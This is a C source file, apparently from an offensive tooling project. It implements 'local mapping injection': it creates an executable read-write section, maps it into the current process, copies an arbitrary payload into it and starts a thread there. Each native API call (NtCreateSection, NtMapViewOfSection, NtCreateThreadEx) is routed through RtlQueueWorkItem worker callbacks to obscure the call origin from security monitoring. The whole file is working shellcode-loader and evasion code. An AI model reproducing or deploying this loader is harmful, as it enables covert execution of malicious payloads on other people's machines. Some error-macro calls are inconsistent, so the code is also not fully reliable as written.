#include "WorkerProxyApis.h"

static
BOOLEAN
CALLBACK
ProxyLoadApi
(
	_In_ PRTL_WORK_CALLBACK WorkerCallback,
	_In_ PVOID Context
)
{

	NTSTATUS	Status		= STATUS_SUCCESS;

	HANDLE		EventHandle = NULL;
	HMODULE		Ntdll		= NULL;

	if ((Ntdll = GetModuleHandleW(L"Ntdll.dll")) == NULL)
	{
		PRINT_ERROR("GetModuleHandleW");
		return FALSE;
	}

#define RESOLVE_NTDLL_API(Type, Function)							\
    static Type Function = NULL;									\
    if (Function == NULL)											\
    {																\
        Function = (Type)GetProcAddress(Ntdll, #Function);			\
        if (Function == NULL)										\
        {															\
            PRINT_ERROR("GetProcAddress");							\
            return FALSE;											\
        }															\
    }

	RESOLVE_NTDLL_API(fnRtlQueueWorkItem, RtlQueueWorkItem);
	RESOLVE_NTDLL_API(fnNtCreateEvent, NtCreateEvent);

#undef RESOLVE_NTDLL_API

	if (!NT_SUCCESS(Status = NtCreateEvent(&EventHandle, EVENT_ALL_ACCESS, NULL, NotificationEvent, FALSE)))
	{
		NT_ERROR("NtCreateEvent", Status);
		return FALSE;
	}

	if (!NT_SUCCESS(Status = RtlQueueWorkItem(WorkerCallback, Context, WT_EXECUTEDEFAULT)))
	{
		NT_ERROR("RtlQueueWorkItem [1]", Status);
		CloseHandle(EventHandle);
		return FALSE;
	}

	if (!NT_SUCCESS(Status = RtlQueueWorkItem((PRTL_WORK_CALLBACK)SetEvent, EventHandle, WT_EXECUTEDEFAULT)))
	{
		NT_ERROR("RtlQueueWorkItem [1]", Status);
		CloseHandle(EventHandle);
		return FALSE;
	}

	WaitForSingleObject(EventHandle, 0x1000);

	if (EventHandle != NULL && EventHandle != INVALID_HANDLE_VALUE)
		CloseHandle(EventHandle);

	return TRUE;

}

NTSTATUS
WorkerProxyNtCreateSection
(
	_Out_		PHANDLE			SectionHandle,
	_In_opt_	PLARGE_INTEGER	MaximumSize,
	_In_		ULONG			SectionPageProtection,
	_In_		ULONG			AllocationAttributes
)
{

	CREATE_SEC_PROXY NtCreateSectionCtx = { 0 };

	if ((NtCreateSectionCtx.NtCreateSectionAddress = GetProcAddress(GetModuleHandleW(L"Ntdll.dll"), "NtCreateSection")) == NULL)
	{
		PRINT_ERROR("GetProcAddress");
		return STATUS_UNSUCCESSFUL;
	}

	NtCreateSectionCtx.SectionHandle			= SectionHandle;
	NtCreateSectionCtx.MaximumSize				= MaximumSize;
	NtCreateSectionCtx.SectionPageProtection	= SectionPageProtection;
	NtCreateSectionCtx.AllocationAttributes		= AllocationAttributes;

	if (NtCreateSectionCtx.SectionHandle == NULL || NtCreateSectionCtx.MaximumSize == NULL)
		return STATUS_INVALID_PARAMETER;

	if (!ProxyLoadApi((PRTL_WORK_CALLBACK)ProxyNtCreateSection, &NtCreateSectionCtx))
	{
		PRINT_ERROR("ProxyLoadApi");
		return STATUS_UNSUCCESSFUL;
	}

	return ((NtCreateSectionCtx.SectionHandle != NULL && NtCreateSectionCtx.MaximumSize != NULL)) ? STATUS_SUCCESS : STATUS_INVALID_PARAMETER;

}

NTSTATUS
WorkerProxyNtMapViewOfSection
(
	_In_		HANDLE				SectionHandle,
	_In_		HANDLE				ProcessHandle,
	_Inout_		PVOID*				BaseAddress,
	_Inout_		PSIZE_T				ViewSize,
	_In_		SECTION_INHERIT		InheritDisposition,
	_In_		ULONG				PageProtection
)
{

	MAP_SEC_PROXY NtmapViewOfSectionCtx = { 0 };

	if ((NtmapViewOfSectionCtx.NtMapViewOfSectionAddress = GetProcAddress(GetModuleHandleW(L"Ntdll.dll"), "NtMapViewOfSection")) == NULL)
	{
		PRINT_ERROR("GetProcAddress");
		return STATUS_UNSUCCESSFUL;
	}

	NtmapViewOfSectionCtx.SectionHandle			= SectionHandle;
	NtmapViewOfSectionCtx.ProcessHandle			= ProcessHandle;
	NtmapViewOfSectionCtx.BaseAddress			= BaseAddress;
	NtmapViewOfSectionCtx.ViewSize				= ViewSize;
	NtmapViewOfSectionCtx.InheritDiposition		= InheritDisposition;
	NtmapViewOfSectionCtx.PageProtection		= PageProtection;

	if (NtmapViewOfSectionCtx.SectionHandle == NULL || NtmapViewOfSectionCtx.ProcessHandle == NULL || NtmapViewOfSectionCtx.PageProtection == 0)
		return STATUS_INVALID_PARAMETER;

	if (!ProxyLoadApi((PRTL_WORK_CALLBACK)ProxyNtMapViewOfSection, &NtmapViewOfSectionCtx))
	{
		PRINT_ERROR("ProxyLoadApi");
		return STATUS_UNSUCCESSFUL;
	}

	return ((NtmapViewOfSectionCtx.SectionHandle != NULL && NtmapViewOfSectionCtx.ProcessHandle != NULL && NtmapViewOfSectionCtx.PageProtection != 0)) ? STATUS_SUCCESS : STATUS_INVALID_PARAMETER;

}

NTSTATUS
WorkerProxyNtCreateThreadEx
(
	_Out_	PHANDLE		ThreadHandle,
	_In_	HANDLE		ProcessHandle,
	_In_	PVOID		StartRoutine
)
{

	CREATE_THREAD_PROXY NtCreateThreadExCtx = { 0 };

	if ((NtCreateThreadExCtx.NtCreateThreadExAddress = GetProcAddress(GetModuleHandleW(L"Ntdll.dll"), "NtCreateThreadEx")) == NULL)
	{
		PRINT_ERROR("GetProcAddress");
		return STATUS_UNSUCCESSFUL;
	}

	NtCreateThreadExCtx.ThreadHandle	= ThreadHandle;
	NtCreateThreadExCtx.ProcessHandle	= ProcessHandle;
	NtCreateThreadExCtx.StartRoutine	= StartRoutine;

	if (NtCreateThreadExCtx.ThreadHandle == NULL || NtCreateThreadExCtx.ProcessHandle == NULL || NtCreateThreadExCtx.StartRoutine == NULL)
		return STATUS_INVALID_PARAMETER;

	if (!ProxyLoadApi((PRTL_WORK_CALLBACK)ProxyNtCreateThreadEx, &NtCreateThreadExCtx))
	{
		PRINT_ERROR("ProxyLoadApi");
		return STATUS_UNSUCCESSFUL;
	}

	return ((NtCreateThreadExCtx.ThreadHandle != NULL && NtCreateThreadExCtx.ProcessHandle != NULL && NtCreateThreadExCtx.StartRoutine != NULL)) ? STATUS_SUCCESS : STATUS_INVALID_PARAMETER;

}

BOOLEAN
LocalMappingInjection
(
	_In_ PVOID	Payload,
	_In_ SIZE_T PayloadSize
)
{

	NTSTATUS		Status			= STATUS_SUCCESS;
	BOOLEAN			State			= TRUE;

	HANDLE			ThreadHandle	= NULL;
	HANDLE			SectionHandle	= NULL;
	PVOID			LocalAddress	= NULL;

	SIZE_T			ViewSize		= PayloadSize;
	LARGE_INTEGER	MaximumSize		= { .QuadPart = (LONGLONG)PayloadSize };

	if (!NT_SUCCESS(Status = WorkerProxyNtCreateSection(&SectionHandle, &MaximumSize, PAGE_EXECUTE_READWRITE, SEC_COMMIT)))
	{
		NT_ERROR("WorkerProxyNtCreateSection");
		State = FALSE; goto _END_FUNC;
	}

	INFO("[0x%p] Section Handle", SectionHandle);

	if (!NT_SUCCESS(Status = WorkerProxyNtMapViewOfSection(SectionHandle, NtCurrentProcess(), &LocalAddress, &ViewSize, 2, PAGE_EXECUTE_READWRITE)))
	{
		NT_ERROR("WorkerProxyNtMapViewOfSection");
		State = FALSE; goto _END_FUNC;
	}

	INFO("[0x%p] Local Base Address", LocalAddress);

	RtlCopyMemory(LocalAddress, Payload, PayloadSize);

	INFO("%zu Bytes --> Local Base Address", PayloadSize);

	if (!NT_SUCCESS(Status = WorkerProxyNtCreateThreadEx(&ThreadHandle, NtCurrentProcess(), LocalAddress)))
	{
		NT_ERROR("WorkerProxyNtCreateThreadEx");
		State = FALSE; goto _END_FUNC;
	}

	INFO("[0x%p] Thread Handle", ThreadHandle);

_END_FUNC:

	if (ThreadHandle != NULL && ThreadHandle != INVALID_HANDLE_VALUE)
		CloseHandle(ThreadHandle);

	if (SectionHandle != NULL && SectionHandle != INVALID_HANDLE_VALUE)
		CloseHandle(SectionHandle);

	return State;

}